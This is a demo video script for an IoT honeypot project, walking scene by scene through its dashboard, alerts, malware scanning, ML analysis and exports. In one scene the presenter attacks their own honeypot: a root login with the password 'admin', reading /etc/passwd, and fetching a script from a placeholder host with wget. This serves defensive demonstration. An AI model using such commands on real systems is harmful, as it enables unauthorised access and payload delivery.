# HoneyBot-IoT — demo video script (≈ 10 minutes)

Record at 1920×1080 with OBS: dashboard in the browser on the left, a terminal on the right.
Before recording, run `docker compose ps` (everything healthy), log in to the dashboard,
and clear old browser tabs. Speak slowly; each scene has its own narration line.

| # | Time | On screen | Narration |
|---|---|---|---|
| 1 | 0:00–0:40 | Title slide, then the architecture diagram | "HoneyBot-IoT is a honeypot that imitates a smart camera, a smart lock and a sensor. It records every attack, analyses it with rules and machine learning, and shows it on a live dashboard." |
| 2 | 0:40–1:30 | `docker compose ps` | "The system runs as 19 containers. The five honeypots sit on an isolated network; a firewall stops them from attacking anyone else, and the database is not reachable from the internet." |
| 3 | 1:30–2:30 | Dashboard → Overview (KPIs, live feed, world map) | "This is the overview: attacks today, unique attackers, top countries, and the live event feed over WebSocket." *(on the server: real attackers; in the lab: start `--profile sim` now)* |
| 4 | 2:30–3:40 | Terminal: `ssh -p 2222 root@<host>`, password `admin`, then `uname -a`, `cat /etc/passwd`, `wget http://example.test/x.sh` | "I'll attack it myself. Weak passwords work, the shell looks like BusyBox on an ARM camera, and the download attempt is captured." |
| 5 | 3:40–4:30 | Dashboard → Sessions → open my session | "My session appears within seconds, with every command, the MITRE ATT&CK techniques, the AI class and a downloadable PCAP." |
| 6 | 4:30–5:20 | Alerts page + Slack/Telegram message on the phone | "A rule fired: brute force followed by malware delivery. The alert arrives on Slack and Telegram, with the same alert never sent twice." |
| 7 | 5:20–6:00 | Malware page (ClamAV verdict, SHA-256) | "Captured files are scanned with ClamAV and stored by their hash, never executed." |
| 8 | 6:00–7:20 | AI page: class distribution, anomalies, forecast; open one narrative | "Module 8: an XGBoost classifier sorts sessions into six classes, an Isolation Forest flags unusual ones, an LSTM forecasts attack volume, and the language model writes a plain-English report for each incident." |
| 9 | 7:20–8:00 | Devices page: risk meter, CPU/memory of the fake devices | "Each fake device has a risk score and realistic state; a reboot command actually 'reboots' it." |
| 10 | 8:00–8:40 | Attacker page for one IP: GreyNoise, history, Block button | "Per attacker: reputation from GreyNoise, all sessions, and blocking with one click." |
| 11 | 8:40–9:20 | Reports → export STIX / CSV; open CSV | "Exports are pseudonymised: IPs are replaced with keyed hashes, so data can be shared safely." |
| 12 | 9:20–10:00 | Test results (`docs/TEST_REPORT.md`), closing slide | "160 automated tests and 92 live checks pass. Thank you." |

## Tips

* Hide passwords: never show `.env` on screen.
* If something lags, cut it in editing; don't wait on camera.
* Export as MP4 (H.264), under 500 MB.

## Short tutorial (for the user manual, 3 minutes)

1. Logging in and the navigation bar.
2. Finding a session and reading the AI report.
3. Blocking an attacker and exporting a report.
